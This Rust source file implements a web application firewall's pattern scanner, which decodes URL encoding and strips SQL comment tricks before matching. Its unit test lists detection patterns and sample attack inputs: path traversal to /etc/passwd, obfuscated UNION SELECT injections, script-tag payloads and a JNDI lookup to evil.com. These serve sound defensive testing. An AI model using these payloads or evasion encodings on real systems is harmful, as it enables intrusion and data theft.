use std::cell::RefCell;

use aho_corasick::{AhoCorasick, MatchKind};

use crate::error::PluginError;

pub const MAX_BODY_SCAN_BYTES: usize = 32 * 1024;
const STACK_BUF_BYTES: usize = 1024;

#[derive(Clone, Copy, PartialEq, Eq)]
pub(crate) enum ScanContext {
    Path,
    Query,
    Header,
    RawBody,
    FormBody,
}

impl ScanContext {
    #[inline(always)]
    const fn convert_plus(self) -> bool {
        matches!(self, Self::Query | Self::FormBody)
    }

    #[inline(always)]
    const fn is_query_like(self) -> bool {
        matches!(self, Self::Query | Self::FormBody)
    }

    #[inline(always)]
    const fn normalize_backslash(self) -> bool {
        matches!(self, Self::Path)
    }
}

thread_local! {
    static TLS_SCRATCH: RefCell<Vec<u8>> = const { RefCell::new(Vec::new()) };
}

#[derive(Clone, Debug)]
pub struct WafEngine {
    ac: Option<AhoCorasick>,
}

impl WafEngine {
    pub fn compile(patterns: &[String]) -> Result<Self, PluginError> {
        if patterns.is_empty() {
            return Ok(Self { ac: None });
        }

        let ac = AhoCorasick::builder()
            .ascii_case_insensitive(true)
            .match_kind(MatchKind::Standard)
            .build(patterns)
            .map_err(|e| PluginError::Config(format!("Failed to compile WAF automaton: {e}")))?;

        Ok(Self { ac: Some(ac) })
    }

    #[inline(always)]
    pub fn is_empty(&self) -> bool {
        self.ac.is_none()
    }

    #[inline]
    pub(crate) fn matches(&self, input: &[u8], ctx: ScanContext) -> bool {
        let Some(ac) = &self.ac else {
            return false;
        };
        if input.is_empty() {
            return false;
        }

        if !needs_normalization(input, ctx) {
            return ac.find(input).is_some();
        }

        if input.len() <= STACK_BUF_BYTES {
            let mut buf = [0u8; STACK_BUF_BYTES];
            return scan_normalized(ac, input, ctx, &mut buf[..input.len()]);
        }

        if input.len() <= MAX_BODY_SCAN_BYTES {
            return TLS_SCRATCH.with(|cell| {
                let mut scratch = cell.borrow_mut();
                if scratch.len() < input.len() {
                    scratch.resize(input.len(), 0);
                }
                scan_normalized(ac, input, ctx, &mut scratch[..input.len()])
            });
        }

        let mut heap_buf = vec![0u8; input.len()];
        scan_normalized(ac, input, ctx, &mut heap_buf)
    }
}

#[inline]
fn scan_normalized(ac: &AhoCorasick, input: &[u8], ctx: ScanContext, buf: &mut [u8]) -> bool {
    let (decoded_len, has_compaction) = decode_percent_passes(input, ctx, buf);
    if ac.find(&buf[..decoded_len]).is_some() {
        return true;
    }
    if has_compaction {
        let compact_len = compact_evasions(buf, decoded_len, ctx);
        return ac.find(&buf[..compact_len]).is_some();
    }
    false
}

#[inline(always)]
fn needs_normalization(bytes: &[u8], ctx: ScanContext) -> bool {
    let convert_plus = ctx.convert_plus();
    let norm_backslash = ctx.normalize_backslash();
    let mut prev_space = false;
    let mut i = 0;

    while i < bytes.len() {
        let b = bytes[i];
        if b == b'%'
            || b == 0
            || matches!(b, b'\t' | b'\r' | b'\n' | 0x0b | 0x0c | b'#')
            || (convert_plus && b == b'+')
            || (norm_backslash && b == b'\\')
        {
            return true;
        }
        if b == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'*' {
            return true;
        }
        if b == b'-' && i + 1 < bytes.len() && bytes[i + 1] == b'-' {
            return true;
        }
        if b == b' ' {
            if prev_space {
                return true;
            }
            prev_space = true;
        } else {
            prev_space = false;
        }
        i += 1;
    }
    false
}

#[inline(always)]
const fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

#[inline(always)]
const fn is_ws(b: u8) -> bool {
    matches!(b, b' ' | b'\t' | b'\r' | b'\n' | 0x0b | 0x0c)
}

fn decode_pass(src: &[u8], dst: &mut [u8], ctx: ScanContext) -> (usize, bool, bool, bool) {
    let convert_plus = ctx.convert_plus();
    let norm_backslash = ctx.normalize_backslash();
    let mut r = 0;
    let mut w = 0;
    let mut changed = false;
    let mut has_percent = false;
    let mut has_compaction = false;
    let mut prev_space = false;

    while r < src.len() {
        let mut b = src[r];
        if b == b'%' && r + 2 < src.len() {
            if let (Some(h), Some(l)) = (hex_val(src[r + 1]), hex_val(src[r + 2])) {
                b = (h << 4) | l;
                changed = true;
                r += 3;
            } else {
                r += 1;
            }
        } else {
            r += 1;
        }

        if b == 0 {
            changed = true;
            continue;
        }
        if convert_plus && b == b'+' {
            b = b' ';
        }
        if b == b'%' {
            has_percent = true;
        }
        if matches!(b, b'\t' | b'\r' | b'\n' | 0x0b | 0x0c | b'#')
            || (norm_backslash && b == b'\\')
            || (b == b' ' && prev_space)
            || (w > 0 && ((dst[w - 1] == b'/' && b == b'*') || (dst[w - 1] == b'-' && b == b'-')))
        {
            has_compaction = true;
        }
        prev_space = b == b' ';
        dst[w] = b;
        w += 1;
    }

    (w, changed, has_percent, has_compaction)
}

fn decode_percent_passes(input: &[u8], ctx: ScanContext, buf: &mut [u8]) -> (usize, bool) {
    let (mut len, mut changed, mut has_percent, mut has_compaction) = decode_pass(input, buf, ctx);

    for _ in 1..3 {
        if !changed || !has_percent {
            break;
        }
        let convert_plus = ctx.convert_plus();
        let norm_backslash = ctx.normalize_backslash();
        let mut r = 0;
        let mut w = 0;
        changed = false;
        has_percent = false;
        let mut prev_space = false;

        while r < len {
            let mut b = buf[r];
            if b == b'%' && r + 2 < len {
                if let (Some(h), Some(l)) = (hex_val(buf[r + 1]), hex_val(buf[r + 2])) {
                    b = (h << 4) | l;
                    changed = true;
                    r += 3;
                } else {
                    r += 1;
                }
            } else {
                r += 1;
            }

            if b == 0 {
                changed = true;
                continue;
            }
            if convert_plus && b == b'+' {
                b = b' ';
            }
            if b == b'%' {
                has_percent = true;
            }
            if matches!(b, b'\t' | b'\r' | b'\n' | 0x0b | 0x0c | b'#')
                || (norm_backslash && b == b'\\')
                || (b == b' ' && prev_space)
                || (w > 0
                    && ((buf[w - 1] == b'/' && b == b'*') || (buf[w - 1] == b'-' && b == b'-')))
            {
                has_compaction = true;
            }
            prev_space = b == b' ';
            buf[w] = b;
            w += 1;
        }
        len = w;
    }

    (len, has_compaction)
}

#[inline]
fn find_block_comment_end(
    buf: &[u8],
    start: usize,
    len: usize,
    stop_at_amp: bool,
) -> Result<usize, usize> {
    let mut end = start;
    while end + 1 < len {
        if stop_at_amp && buf[end] == b'&' {
            return Err(end);
        }
        if buf[end] == b'*' && buf[end + 1] == b'/' {
            return Ok(end + 2);
        }
        end += 1;
    }
    Err(len)
}

#[inline]
fn find_line_comment_end(
    buf: &[u8],
    start: usize,
    len: usize,
    stop_at_amp: bool,
) -> Result<usize, usize> {
    let mut end = start;
    while end < len {
        let b = buf[end];
        if stop_at_amp && b == b'&' {
            return Err(end);
        }
        if b == b'\n' || b == b'\r' {
            let mut next = end + 1;
            while next < len && (buf[next] == b'\n' || buf[next] == b'\r') {
                next += 1;
            }
            return Ok(next);
        }
        end += 1;
    }
    Err(len)
}

fn compact_evasions(buf: &mut [u8], len: usize, ctx: ScanContext) -> usize {
    let stop_at_amp = ctx.is_query_like();
    let norm_backslash = ctx.normalize_backslash();
    let mut r = 0;
    let mut w = 0;
    let mut last_was_space = false;
    let mut in_mysql_versioned = false;
    let mut no_close_comment_until = 0usize;
    let mut no_newline_until = 0usize;

    while r < len {
        if in_mysql_versioned && buf[r] == b'*' && r + 1 < len && buf[r + 1] == b'/' {
            in_mysql_versioned = false;
            r += 2;
            if !last_was_space {
                buf[w] = b' ';
                w += 1;
                last_was_space = true;
            }
            continue;
        }

        if buf[r] == b'/' && r + 1 < len && buf[r + 1] == b'*' {
            if r + 2 < len && buf[r + 2] == b'!' {
                r += 3;
                while r < len && buf[r].is_ascii_digit() {
                    r += 1;
                }
                in_mysql_versioned = true;
                if !last_was_space {
                    buf[w] = b' ';
                    w += 1;
                    last_was_space = true;
                }
                continue;
            }

            if r >= no_close_comment_until {
                match find_block_comment_end(buf, r + 2, len, stop_at_amp) {
                    Ok(next) => {
                        r = next;
                        if !last_was_space {
                            buf[w] = b' ';
                            w += 1;
                            last_was_space = true;
                        }
                        continue;
                    }
                    Err(limit) => no_close_comment_until = limit,
                }
            }
        }

        if buf[r] == b'-' && r + 1 < len && buf[r + 1] == b'-' && r >= no_newline_until {
            match find_line_comment_end(buf, r + 2, len, stop_at_amp) {
                Ok(next) => {
                    r = next;
                    if !last_was_space {
                        buf[w] = b' ';
                        w += 1;
                        last_was_space = true;
                    }
                    continue;
                }
                Err(limit) => no_newline_until = limit,
            }
        }

        if buf[r] == b'#' && r >= no_newline_until {
            match find_line_comment_end(buf, r + 1, len, stop_at_amp) {
                Ok(next) => {
                    r = next;
                    if !last_was_space {
                        buf[w] = b' ';
                        w += 1;
                        last_was_space = true;
                    }
                    continue;
                }
                Err(limit) => no_newline_until = limit,
            }
        }

        let mut b = buf[r];
        if stop_at_amp && b == b'&' {
            in_mysql_versioned = false;
        }
        if norm_backslash && b == b'\\' {
            b = b'/';
        }
        if is_ws(b) {
            if !last_was_space {
                buf[w] = b' ';
                w += 1;
                last_was_space = true;
            }
        } else {
            buf[w] = b;
            w += 1;
            last_was_space = false;
        }
        r += 1;
    }

    w
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn anti_evasion_scan() {
        let engine = WafEngine::compile(&[
            "../".into(),
            "union select".into(),
            "<script".into(),
            "${jndi:".into(),
        ])
        .unwrap();

        assert!(engine.matches(b"/static/%252e%252e%252fetc/passwd", ScanContext::Path));
        assert!(engine.matches(b"/static/%%32%65%%32%65%%32%66etc/passwd", ScanContext::Path));
        assert!(engine.matches(b"/static/..%5cetc%5cpasswd", ScanContext::Path));
        assert!(engine.matches(b"/static/%2e%00%2e/etc/passwd", ScanContext::Path));

        assert!(engine.matches(b"id=1+UNION%2F*evasion*%2FSELECT+1", ScanContext::Query));
        assert!(engine.matches(b"id=1+UNION/*$*/SELECT+1", ScanContext::Query));
        assert!(engine.matches(b"id=1+UNION/*<*/SELECT+1", ScanContext::Query));
        assert!(engine.matches(b"id=1+/*!50000UNION*/+/*!50000SELECT*/+1", ScanContext::Query));
        assert!(engine.matches(b"id=1+UNION--comment%0ASELECT+1", ScanContext::Query));
        assert!(engine.matches(b"id=1+UNION%0bSELECT+1", ScanContext::Query));

        assert!(engine.matches(b"q=/*<script>alert(1)</script>*/", ScanContext::Query));
        assert!(engine.matches(b"q=<scr%00ipt>alert(1)</script>", ScanContext::Query));
        assert!(engine.matches(b"/*${jndi:ldap://evil.com}*/", ScanContext::Header));

        assert!(!engine.matches(b"a=/*&id=union+hello&b=*/", ScanContext::Query));
        assert!(engine.matches(b"a=/*&id=union+select&b=*/", ScanContext::Query));
        assert!(!engine.matches(b"q=hello--world&next=test", ScanContext::Query));

        assert!(engine.matches(b"user=1+UNION+SELECT+1", ScanContext::FormBody));
        assert!(!engine.matches(b"{\"userId\":\"Alice\",\"ok\":true}", ScanContext::RawBody));
        assert!(!engine.matches(b"a=/*!50000&b=union*/+select", ScanContext::Query));
    }
}
